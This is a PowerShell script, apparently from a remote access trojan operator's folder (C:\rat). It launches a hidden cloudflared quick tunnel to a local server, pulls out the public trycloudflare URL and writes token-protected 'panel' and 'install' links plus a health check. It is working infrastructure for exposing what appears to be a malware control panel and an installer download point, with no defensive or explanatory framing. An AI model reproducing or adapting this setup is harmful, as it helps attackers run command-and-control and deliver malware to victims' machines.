cd C:\rat
Get-Process cloudflared -ErrorAction SilentlyContinue | Stop-Process -Force
$log = "C:\rat\cf2.log"
Remove-Item $log -ErrorAction SilentlyContinue
Start-Process -FilePath "C:\rat\cloudflared.exe" -ArgumentList "tunnel","--url","http://localhost:8080" -RedirectStandardError $log -WindowStyle Hidden
$u = $null
for ($i = 0; $i -lt 30; $i++) {
  Start-Sleep 1
  if (Test-Path $log) {
    $m = Select-String -Path $log -Pattern 'https://[a-z0-9-]+\.trycloudflare\.com' -AllMatches | Select-Object -First 1
    if ($m) { $u = $m.Matches[0].Value; break }
  }
}
if (-not $u) { Write-Host "NAO PEGOU A URL - veja C:\rat\cf2.log" -ForegroundColor Red; exit }
$h = $u -replace '^https://',''
"$h" | Set-Content C:\rat\host.txt -Encoding ascii
"https://$h/?t=m4t7k2p9x6v3n8b5z1q0w7r2" | Set-Content C:\rat\painel-url.txt -Encoding ascii
"https://$h/i?t=m4t7k2p9x6v3n8b5z1q0w7r2" | Set-Content C:\rat\instalar-url.txt -Encoding ascii
Start-Sleep 3
Write-Host "PAINEL:" -ForegroundColor Cyan
Get-Content C:\rat\painel-url.txt
Write-Host "INSTALAR:" -ForegroundColor Cyan
Get-Content C:\rat\instalar-url.txt
Write-Host "HEALTH:" -ForegroundColor Cyan
try { Invoke-RestMethod "https://$h/health?t=m4t7k2p9x6v3n8b5z1q0w7r2" } catch { "health falhou: $_" }
